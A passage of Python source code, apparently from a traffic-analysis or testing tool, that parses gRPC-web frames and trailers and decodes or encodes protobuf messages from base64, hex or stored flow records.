    trailers: dict[str, str] = {}
    any_compressed = False
    frame_count = 0
    while pos < len(raw):
        if pos + 5 > len(raw):
            return None
        flags = raw[pos]
        if flags not in (0x00, 0x01, 0x80, 0x81):
            return None
        frame_len = int.from_bytes(raw[pos + 1 : pos + 5], "big")
        end = pos + 5 + frame_len
        if end > len(raw):
            return None
        frame_body = raw[pos + 5 : end]
        if flags & 0x01:
            any_compressed = True
            frame_body = _bounded_gzip_decompress(frame_body, max_bytes=max_decompressed_bytes)
        if flags & 0x80:
            trailers.update(_parse_grpc_web_trailers(frame_body))
        else:
            data_frames.append(frame_body)
        frame_count += 1
        pos = end
    if frame_count == 0:
        return None
    return data_frames, trailers, any_compressed


def _coerce_proto_bytes(
    store: "HuntStore | None",
    run: dict[str, Any] | None,
    data: str,
    *,
    part: str = "auto",
    grpc_web_text: bool = False,
) -> tuple[bytes | None, bool, str | None]:
    raw = (data or "").strip()
    if not raw:
        return None, False, "proto decode requires data (base64/hex payload or flow_id)"
    part_norm = (part or "auto").strip().lower()
    if part_norm not in ("auto", "request", "response"):
        return None, False, f"invalid part {part!r}; use auto, request, or response"
    if raw.startswith("flow_") and store is not None and run is not None:
        obs = store.get_observation(raw)
        if obs is None or str(obs["target_id"]) != str(run["target_id"]):
            return None, False, f"flow {raw!r} not found for this target"
        fpath = Path(str(obs["flow_file_ref"]))
        if not fpath.exists():
            return None, False, f"flow file for {raw!r} is missing on disk"
        with gzip.open(fpath, "rt", encoding="utf-8") as gz:
            flow = json.loads(gz.read())
        try:
            req_body = _flow_body(flow, "request")
            resp_body = _flow_body(flow, "response")
        except (binascii.Error, ValueError) as exc:
            return None, False, f"cannot decode base64 body in flow {raw!r}: {exc}"
        legacy_body = flow.get("body")
        req_ct = _header_ci(flow.get("request_headers"), "content-type")
        resp_ct = _header_ci(flow.get("response_headers"), "content-type") or str(flow.get("content_type") or "")

        selected_body: Any = None
        selected_ct = ""
        if part_norm == "request":
            selected_body = req_body
            selected_ct = req_ct
            if not selected_body:
                return None, False, f"flow {raw!r} has no request_body"
        elif part_norm == "response":
            selected_body = resp_body if resp_body not in (None, "") else legacy_body
            selected_ct = resp_ct
            if not selected_body:
                return None, False, f"flow {raw!r} has no response_body"
        else:
            req_is_proto = any(h in req_ct.lower() for h in _PROTO_CONTENT_TYPE_HINTS)
            resp_is_proto = any(h in resp_ct.lower() for h in _PROTO_CONTENT_TYPE_HINTS)
            if req_body not in (None, "") and req_is_proto:
                selected_body, selected_ct = req_body, req_ct
            elif resp_body not in (None, "") and resp_is_proto:
                selected_body, selected_ct = resp_body, resp_ct
            elif legacy_body not in (None, ""):
                selected_body, selected_ct = legacy_body, resp_ct or req_ct
            elif req_body not in (None, ""):
                selected_body, selected_ct = req_body, req_ct
            elif resp_body not in (None, ""):
                selected_body, selected_ct = resp_body, resp_ct
            else:
                return None, False, f"flow {raw!r} has no request_body or response_body"

        is_text = bool(grpc_web_text or "grpc-web-text" in selected_ct.lower())
        if is_text:
            text_val = selected_body if isinstance(selected_body, str) else bytes(selected_body).decode("ascii", errors="replace")
            try:
                return _decode_grpc_web_text(text_val), True, None
            except (binascii.Error, ValueError) as exc:
                return None, True, f"grpc-web-text decode failed for {raw!r}: {exc}"
        raw_out = (
            selected_body.encode("latin-1", errors="replace")
            if isinstance(selected_body, str)
            else bytes(selected_body or b"")
        )
        return raw_out, False, None

    if grpc_web_text:
        try:
            return _decode_grpc_web_text(raw), True, None
        except (binascii.Error, ValueError) as exc:
            return None, True, f"grpc-web-text decode failed: {exc}"

    compact = re.sub(r"\s+", "", raw)
    if "=" in compact.rstrip("="):
        try:
            return _decode_grpc_web_text(compact), True, None
        except (binascii.Error, ValueError):
            pass

    hexed = raw.replace(" ", "").replace("\n", "")
    if len(hexed) >= 2 and len(hexed) % 2 == 0 and re.fullmatch(r"[0-9a-f]+", hexed):
        try:
            return binascii.unhexlify(hexed), False, None
        except (binascii.Error, ValueError):
            pass

    try:
        return base64.b64decode(raw, validate=True), False, None
    except (binascii.Error, ValueError):
        pass
    try:
        return binascii.unhexlify(hexed), False, None
    except (binascii.Error, ValueError):
        return None, False, "could not interpret data as base64, hex, or a flow_id"


def _normalize_typedef(typedef: dict[str, Any]) -> dict[str, Any]:
    """Ensure every typedef field entry has 'name' (required by blackboxprotobuf.encode_message)."""
    out: dict[str, Any] = {}
    for k, v in typedef.items():
        if isinstance(v, dict):
            entry = dict(v)
            entry.setdefault("name", "")
            sub = entry.get("message_typedef")
            if isinstance(sub, dict):
                entry["message_typedef"] = _normalize_typedef(sub)
            out[str(k)] = entry
        else:
            out[str(k)] = v
    return out


def _prepare_encode_message(message: dict[str, Any], typedef: dict[str, Any]) -> dict[str, Any]:
    """Convert hex-encoded bytes values from decode output back to bytes for encode_message."""
    by_name: dict[str, dict[str, Any]] = {}
    for fdef in typedef.values():
        if isinstance(fdef, dict):
            fname = str(fdef.get("name") or "")
            if fname:
                by_name[fname] = fdef

    def _convert(val: Any, fdef: dict[str, Any]) -> Any:
        ftype = fdef.get("type")
        if isinstance(val, list):
            return [_convert(item, fdef) for item in val]
        if ftype == "bytes" and isinstance(val, str):
            try:
                return bytes.fromhex(val)
            except ValueError:
                return val.encode("utf-8")
        if ftype == "message" and isinstance(val, dict):
            sub_td = fdef.get("message_typedef")
            if isinstance(sub_td, dict):
                return _prepare_encode_message(val, sub_td)
        return val

    out: dict[str, Any] = {}
    for k, v in message.items():
        fdef = typedef.get(str(k)) or by_name.get(str(k))
        out[k] = _convert(v, fdef) if isinstance(fdef, dict) else v
    return out


def _jsonify_proto_message(message: Any) -> Any:
    return json.loads(json.dumps(message, default=lambda b: b.hex() if isinstance(b, (bytes, bytearray)) else str(b)))


def handle_proto_op(store: "HuntStore | None", run: dict[str, Any] | None, payload: dict[str, Any]) -> dict[str, Any]:
    action = str(payload.get("action", "decode")).strip().lower()
    if action not in ("decode", "encode"):
        return {"ok": False, "error": f"unknown proto action {action!r}; use decode or encode"}
    import blackboxprotobuf  # declared dependency (pyproject); imported lazily, proto ops are rare

    if action == "encode":
        msg_raw = payload.get("message")
        if msg_raw is None:
            msg_raw = payload.get("message_json")
        if isinstance(msg_raw, str):
            try:
                msg_raw = json.loads(msg_raw)
            except ValueError as exc:
                return {"ok": False, "error": f"message_json must be valid JSON: {exc}"}
        if not isinstance(msg_raw, dict):
            return {"ok": False, "error": "proto encode requires message (JSON object)"}

        td_raw = payload.get("typedef")
        if td_raw is None:
            td_raw = payload.get("typedef_json")
        if isinstance(td_raw, str):
            try:
                td_raw = json.loads(td_raw)
            except ValueError as exc:
                return {"ok": False, "error": f"typedef_json must be valid JSON: {exc}"}
        if not isinstance(td_raw, dict):
            return {"ok": False, "error": "proto encode requires typedef (JSON object)"}

        norm_td = _normalize_typedef(td_raw)
        prepared_msg = _prepare_encode_message(msg_raw, norm_td)
        try:
            proto_bytes = bytes(blackboxprotobuf.encode_message(prepared_msg, norm_td))
        except Exception as exc:
            return {"ok": False, "error": f"protobuf encode failed: {exc}"}

        use_gzip = bool(payload.get("gzip", False))
        grpc_web_text = bool(payload.get("grpc_web_text", False))
        framed = bool(payload.get("grpc_web", False) or use_gzip or grpc_web_text)
        if framed:
            body_bytes = gzip.compress(proto_bytes) if use_gzip else proto_bytes
            flag_byte = b"\x01" if use_gzip else b"\x00"
            wire = flag_byte + len(body_bytes).to_bytes(4, "big") + body_bytes
        else:
            wire = proto_bytes

        b64 = base64.b64encode(wire).decode("ascii")
        res: dict[str, Any] = {
            "ok": True,
            "hex": wire.hex(),
            "base64": b64,
            "byte_length": len(wire),
            "grpc_web_framed": framed,
            "gzip_compressed": use_gzip,
            "grpc_web_text": grpc_web_text,
        }
        return res

    raw_bytes, is_text, err = _coerce_proto_bytes(
        store,
        run,
        str(payload.get("data", "")),
        part=str(payload.get("part") or "auto"),
        grpc_web_text=bool(payload.get("grpc_web_text", False)),
    )
    if err:
        return {"ok": False, "error": err}
    if not raw_bytes:
        return {"ok": False, "error": "proto decode payload is empty"}

    parsed_frames: tuple[list[bytes], dict[str, str], bool] | None = None
    try:
        parsed_frames = _parse_grpc_web_frames(raw_bytes)
    except _GzipSizeLimitError as exc:
        return {"ok": False, "error": str(exc)}
    except (OSError, EOFError, zlib.error):
        parsed_frames = None

    last_err: str | None = None
    if parsed_frames is not None:
        data_frames, trailers, any_compressed = parsed_frames
        if not data_frames and trailers:
            out: dict[str, Any] = {
                "ok": True,
                "decoded": {},
                "typedef": {},
                "grpc_web_framed": True,
                "trailers": trailers,
            }
            if is_text:
                out["grpc_web_text"] = True
            if any_compressed:
                out["gzip_compressed"] = True
            return out
        try:
            decoded_frames: list[dict[str, Any]] = []
            for frame_bytes in data_frames:
                message, typedef = blackboxprotobuf.decode_message(frame_bytes)
                decoded_frames.append({"decoded": _jsonify_proto_message(message), "typedef": typedef})
            if decoded_frames:
                out = {
                    "ok": True,
                    "decoded": decoded_frames[0]["decoded"],
                    "typedef": decoded_frames[0]["typedef"],
                    "grpc_web_framed": True,
                }
                if len(decoded_frames) > 1:
                    out["frames"] = decoded_frames
                if trailers:
                    out["trailers"] = trailers
                if is_text:
                    out["grpc_web_text"] = True
                if any_compressed:
                    out["gzip_compressed"] = True
                return out
        except Exception as exc:
            last_err = str(exc)

    try:
        message, typedef = blackboxprotobuf.decode_message(raw_bytes)
        out = {
            "ok": True,
            "decoded": _jsonify_proto_message(message),
            "typedef": typedef,
            "grpc_web_framed": False,
        }
        if is_text:
            out["grpc_web_text"] = True
        return out
    except Exception as exc:  # blackboxprotobuf raises bare Exceptions on malformed wire data
        last_err = str(exc)
    return {"ok": False, "error": f"protobuf decode failed: {last_err}"}
